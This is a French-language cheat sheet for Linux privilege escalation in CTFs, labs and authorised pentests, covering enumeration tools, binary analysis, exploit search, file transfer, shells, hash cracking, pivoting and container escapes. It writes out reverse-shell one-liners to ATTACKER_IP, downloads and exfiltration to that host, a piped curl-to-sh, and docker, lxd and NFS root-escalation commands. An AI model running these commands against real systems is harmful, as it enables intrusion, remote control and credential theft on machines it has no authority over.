# Tools — Linux Privilege Escalation (Usage Guide)

> Référence pratique des outils utilisés en énumération/exploitation locale Linux (CTF, labs, pentest autorisé).  
> Principe : **les outils accélèrent, ils ne remplacent pas la compréhension**. Valide toujours manuellement les résultats.

---

## 1. Règles d'usage (avant de lancer un outil)

- **Connais ce que tu exécutes** : lis le script/binaire si possible (surtout depuis Internet).
- **Travaille dans un dossier contrôlé** : `/tmp`, `/dev/shm`, ou `/tmp/opencode` (selon contexte).
- **Sauvegarde la sortie** : `tool | tee /tmp/tool.out`.
- **Réduis le bruit en pentest réel** : linpeas peut être bruyant; préfère l'énum manuelle ciblée.
- **Vérifie l'archi** : `uname -m` / `arch` avant de transférer un binaire (x86_64, aarch64, etc.).

---

## 2. Enumération automatique (local)

### linPEAS (PEASS-ng)
**But** : énumération complète, met en évidence les vecteurs probables (couleurs).  
**Quand** : premier gros scan après l'énum manuelle de base.

```bash
# Sur l'attaquant (servir le fichier)
python3 -m http.server 8000

# Sur la cible
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh | tee /tmp/linpeas.out

# Sans téléchargement (si Internet sortant autorisé)
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Options utiles
./linpeas.sh -a           # all checks (plus long/bruyant)
./linpeas.sh -s           # superfast/stealthier (moins complet)
./linpeas.sh -h           # aide
```

**À lire en priorité** : sections rouges/jaunes (sudo, SUID, capabilities, cron, writable files, NFS, creds). Confirmer chaque finding manuellement.

---

### LinEnum
**But** : énumération classique, sortie lisible.  
**Quand** : alternative légère à linpeas.

```bash
wget http://ATTACKER_IP:8000/LinEnum.sh -O /tmp/LinEnum.sh
chmod +x /tmp/LinEnum.sh
./LinEnum.sh -t           # thorough
./LinEnum.sh -r /tmp/linenum.out -e /tmp/  # report + export dir
./LinEnum.sh -h
```

---

### Linux Smart Enumeration (lse.sh)
**But** : énumération par niveaux de détail, bon signal/bruit.  
**Quand** : quand tu veux une vue progressive.

```bash
wget http://ATTACKER_IP:8000/lse.sh -O /tmp/lse.sh
chmod +x /tmp/lse.sh
./lse.sh -l 0             # niveau 0 (rapide, infos de base)
./lse.sh -l 1             # niveau 1 (intéressant, recommandé)
./lse.sh -l 2             # niveau 2 (tout, verbeux)
./lse.sh -l 1 -i          # interactif (demande avant certains checks)
```

---

### unix-privesc-check
**But** : script d'audit plus ancien mais utile en baseline.  
```bash
./unix-privesc-check standard > /tmp/upc.txt
./unix-privesc-check detailed > /tmp/upc_full.txt
```

---

### sudo_killer
**But** : auditer les règles sudo, versions et abus connus.  
```bash
./sudo_killer.sh -c       # CVE checks
./sudo_killer.sh -s       # sudo rules analysis
./sudo_killer.sh -r report.txt
```

---

## 3. Monitoring de processus / cron

### pspy
**But** : observer les processus exécutés par d'autres utilisateurs/cron **sans root**. Outil clé pour découvrir les tâches planifiées cachées.  
**Quand** : rien d'intéressant dans `/etc/crontab`, suspicion de cron/script périodique.

```bash
# Choisir le bon binaire (arch)
uname -m
# x86_64  -> pspy64
# i686    -> pspy32
# arm/aarch64 -> build/variant adaptée

wget http://ATTACKER_IP:8000/pspy64 -O /tmp/pspy64
chmod +x /tmp/pspy64
/tmp/pspy64

# Options utiles
./pspy64 -pf -i 1000      # print commands+file system events, interval 1s
./pspy64 -f               # suivre les événements filesystem
```

**Ce qu'il faut observer** : commandes qui reviennent chaque minute, scripts exécutés par UID 0, chemins modifiables.

---

### Commandes manuelles de monitoring (fallback)
```bash
# Snapshot process (si pas de pspy)
while true; do ps -eo user,args --no-headers 2>/dev/null | sort -u; sleep 1; done

# Surveiller un dossier
while true; do ls -la /opt/scripts 2>/dev/null; sleep 2; done

# Cron/systemd
watch -n 10 'systemctl list-timers --all 2>/dev/null | head'
```

---

## 4. Outils d'énumération manuelle (built-in)

Ces commandes sont souvent déjà présentes sur la cible.

### Identification système
```bash
id; whoami; hostname
uname -a; cat /etc/os-release; arch
echo $SHELL; echo $PATH; env | sort
```

### Sudo / privilèges
```bash
sudo -l
sudo -V | head -2
```

### Fichiers SUID/SGID
```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null
```

### Capabilities
```bash
getcap -r / 2>/dev/null
```

### Fichiers/dossiers writables
```bash
find / -writable -type f ! -path "/proc/*" ! -path "/sys/*" 2>/dev/null | head
find / -writable -type d ! -path "/proc/*" ! -path "/sys/*" 2>/dev/null | head
find /etc -writable 2>/dev/null
```

### Processus / réseau / cron
```bash
ps aux
ps -ef --forest
ss -tunlp
netstat -tunlp 2>/dev/null
cat /etc/crontab
ls -la /etc/cron.* /var/spool/cron/crontabs/ 2>/dev/null
systemctl list-timers --all 2>/dev/null
```

### Recherche de credentials
```bash
grep -RIn "password\|passwd\|DB_PASS\|secret\|token" /var/www /opt /srv /home /etc 2>/dev/null | head
find / -name "*.env" -o -name "*.bak" -o -name "*config*.php" -o -name "wp-config.php" 2>/dev/null
cat ~/.bash_history 2>/dev/null
```

---

## 5. Analyse de binaires (SUID/custom)

### file / strings
```bash
file /usr/local/bin/target
strings -n 6 /usr/local/bin/target
strings /usr/local/bin/target | grep -Ei "system|exec|/bin|passwd|tmp|home|lib"
```
**But** : repérer commandes appelées, chemins hardcodés, fonctions dangereuses.

### ltrace / strace
```bash
ltrace /usr/local/bin/target
strace -f /usr/local/bin/target
strace -f /usr/local/bin/target 2>&1 | grep -iE "exec|open|access|no such file"
```
**But** : voir les appels libc (`system`, `popen`) et les fichiers ouverts/manquants (indices pour PATH/SO hijack).

### ldd / readelf / objdump
```bash
ldd /usr/local/bin/target
readelf -d /usr/local/bin/target | grep -E "RPATH|RUNPATH"
objdump -p /usr/local/bin/target | grep -E "RPATH|RUNPATH|NEEDED"
```
**But** : identifier shared objects et chemins de chargement (hijack `.so`).

### Ghidra / radare2 (analyse plus poussée)
```bash
# radare2 (local)
r2 -A /usr/local/bin/target
# puis: afl, pdf @ main
```
**But** : comprendre la logique d'un binaire custom quand `strings` ne suffit pas.

---

## 6. Exploitation / recherche d'exploits

### GTFOBins (référence)
**But** : savoir abuser un binaire autorisé via sudo/SUID/capabilities.  
**Usage** : chercher le nom du binaire sur https://gtfobins.github.io/ et ouvrir la section correspondante (`sudo`, `SUID`, `Capabilities`, `File read`, `File write`).

```bash
# Exemple de réflexion:
# sudo -l -> /usr/bin/find autorisé
# => GTFOBins "find" + sudo => find . -exec /bin/sh \; -quit
```

### GTFOArgs
**But** : complément pour abus via arguments/wildcards.  
https://gtfoargs.github.io/

---

### searchsploit (Exploit-DB local)
**But** : trouver des exploits locaux/publics par nom/version.  
```bash
searchsploit linux kernel 4.4 privilege escalation
searchsploit ubuntu 16.04 local
searchsploit polkit pkexec
searchsploit sudo 1.8.27

# Miroir/copie d'un exploit dans le dossier courant
searchsploit -m linux/local/40839.c

# Examiner
searchsploit -x linux/local/40839.c

# Mettre à jour la base
searchsploit -u
```

**Bon usage** : filtrer par version exacte, lire le code, adapter avant exécution.

---

### linux-exploit-suggester / LES2
**But** : suggérer des CVE kernel/local possibles.  
**Attention** : faux positifs fréquents. Toujours confirmer manuellement.

```bash
# linux-exploit-suggester (LES)
./linux-exploit-suggester.sh
./linux-exploit-suggester.sh --kernel 4.4.0-116-generic

# LES2 (perl)
./linux-exploit-suggester-2.pl
./linux-exploit-suggester-2.pl --kernel 5.4.0
```

---

### Metasploit `local_exploit_suggester` (quand une session Meterpreter existe)
```text
use post/multi/recon/local_exploit_suggester
set SESSION 1
run
```
**But** : suggérer des modules locaux. Utile en lab; à valider manuellement.

---

## 7. Compilation / adaptation d'exploits

### gcc
```bash
# Compilation simple
gcc exploit.c -o exploit

# Statique (évite dépendances glibc sur cible)
gcc exploit.c -o exploit -static

# Threaded (DirtyCow et certains exploits)
gcc -pthread dirty.c -o dirty -lcrypt

# Shared object (hijack .so)
gcc -shared -fPIC -o libevil.so libevil.c

# 32-bit
gcc -m32 exploit.c -o exploit32
```

**Conseils** :
- Compiler sur une machine avec ABI proche de la cible si possible.
- Vérifier `file exploit` et `ldd exploit`.
- Si pas de gcc sur cible : compiler côté attaquant puis transférer.

---

## 8. Transfert de fichiers

### Serveur HTTP Python (attaquant)
```bash
# Dans le dossier contenant les outils
python3 -m http.server 8000
# puis sur la cible: wget/curl http://ATTACKER_IP:8000/file
```

### wget / curl (cible)
```bash
wget http://ATTACKER_IP:8000/linpeas.sh -O /tmp/linpeas.sh
curl http://ATTACKER_IP:8000/linpeas.sh -o /tmp/linpeas.sh
```

### scp (si SSH dispo)
```bash
# Depuis l'attaquant vers la cible
scp linpeas.sh user@TARGET:/tmp/linpeas.sh

# Depuis la cible vers l'attaquant (si SSH attaquant ouvert)
scp /tmp/loot.txt attacker@ATTACKER_IP:/tmp/
```

### netcat (nc)
```bash
# Attaquant (envoie)
nc -lvnp 9001 < linpeas.sh

# Cible (reçoit)
nc ATTACKER_IP 9001 > /tmp/linpeas.sh
```

### base64 (petits fichiers, pas de canal direct)
```bash
# Attaquant
base64 -w0 exploit > exploit.b64
# copier le contenu

# Cible
echo '<BASE64_ICI>' | base64 -d > /tmp/exploit
chmod +x /tmp/exploit
```

### python (fallback download)
```bash
python3 -c "import urllib.request; urllib.request.urlretrieve('http://ATTACKER_IP:8000/linpeas.sh','/tmp/linpeas.sh')"
```

---

## 9. Shells, TTY, stabilisation

### Reverse shell (exemples)
```bash
# Bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Netcat (si -e supporté)
nc -e /bin/sh ATTACKER_IP 4444

# Netcat FIFO (fallback)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

# Python
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

Listener attaquant :
```bash
nc -lvnp 4444
# ou
rlwrap nc -lvnp 4444   # historique/flèches
```

### Stabiliser un TTY
```bash
# Sur la cible
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

# Ctrl+Z (background)
# Sur l'attaquant
stty raw -echo; fg

# Puis sur la cible
stty rows 40 cols 160
reset
```

### socat (shell full TTY)
```bash
# Attaquant
socat file:`tty`,raw,echo=0 tcp-listen:4444

# Cible
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

---

## 10. Cracking / credentials

### john (John the Ripper)
```bash
# Cracker un hash Linux (shadow)
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt

# Combiner passwd+shadow
unshadow /tmp/passwd /tmp/shadow > /tmp/unshadowed.txt
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/unshadowed.txt
```

### hashcat
```bash
# SHA512Crypt ($6$) - hash Linux courant
hashcat -m 1800 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# MD5Crypt ($1$)
hashcat -m 500 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# SHA256Crypt ($5$)
hashcat -m 7400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

### openssl / mkpasswd (générer des hashs)
```bash
openssl passwd -1 -salt xyz password123      # MD5Crypt
openssl passwd -6 password123                 # SHA512Crypt
mkpasswd -m sha-512 password123
```

---

## 11. Réseau / pivot / port forwarding

### ssh (local/remote forwarding)
```bash
# Local port forward: accéder à un service 127.0.0.1:8080 de la cible depuis ton host
ssh -L 8080:127.0.0.1:8080 user@TARGET

# Remote port forward (exposer ton port local sur la cible)
ssh -R 9001:127.0.0.1:9001 user@TARGET

# Dynamic SOCKS proxy
ssh -D 1080 user@TARGET
```

### chisel
**But** : port forwarding/tunnel quand SSH n'est pas pratique.  
```bash
# Attaquant (serveur)
./chisel server -p 9001 --reverse

# Cible (client) - expose le port local 8080 de la cible sur l'attaquant:8080
./chisel client ATTACKER_IP:9001 R:8080:127.0.0.1:8080
```

### socat (relay simple)
```bash
# Forward local
socat TCP-LISTEN:8080,fork TCP:127.0.0.1:80
```

---

## 12. Outils conteneurs / contexte spécifique

### docker
```bash
docker images
docker ps -a
# Si membre du groupe docker:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### lxc/lxd
```bash
lxc image list
lxc init <image> privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```

### deepce (enum conteneur)
```bash
./deepce.sh
```
**But** : énumérer les opportunités d'évasion/privesc dans un conteneur.

---

## 13. NFS

```bash
# Sur la cible
cat /etc/exports
showmount -e 127.0.0.1

# Sur l'attaquant (en root local)
mkdir -p /mnt/nfs
mount -t nfs TARGET:/srv/share /mnt/nfs
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash

# Sur la cible
/srv/share/bash -p
```

---

## 14. Références rapides (ressources)

| Ressource | URL | Usage |
|---|---|---|
| GTFOBins | https://gtfobins.github.io/ | abus sudo/SUID/capabilities |
| GTFOArgs | https://gtfoargs.github.io/ | abus d'arguments |
| HackTricks Linux PrivEsc | https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html | méthodo + techniques |
| PayloadsAllTheThings | https://github.com/swisskyrepo/PayloadsAllTheThings | payloads/cheatsheets |
| PEASS-ng | https://github.com/peass-ng/PEASS-ng | linpeas/winpeas |
| pspy | https://github.com/DominicBreuker/pspy | monitoring process |
| LES | https://github.com/The-Z-Labs/linux-exploit-suggester | suggesteur kernel |
| LES2 | https://github.com/jondonas/linux-exploit-suggester-2 | suggesteur kernel |
| LSE | https://github.com/diego-treitos/linux-smart-enumeration | enum Linux |
| LinEnum | https://github.com/rebootuser/LinEnum | enum Linux |
| Exploit-DB | https://www.exploit-db.com/ | exploits publics |
| RevShells | https://www.revshells.com/ | générateur reverse shells |
| CyberChef | https://gchq.github.io/CyberChef/ | decode/encode/analyse |

---

## 15. Checklist "tools" minimale (CTF)

```text
[ ] python3 -m http.server prêt sur l'attaquant
[ ] linpeas.sh / lse.sh disponibles
[ ] pspy64 prêt (bon arch)
[ ] nc/rlwrap pour listener
[ ] chisel si port forwarding prévu
[ ] searchsploit à jour
[ ] wordlist (rockyou) accessible si crack
[ ] gcc ou binaire précompilé si exploit kernel/userspace
```

---

*Usage autorisé uniquement (CTF/labs/pentest avec permission écrite).*  
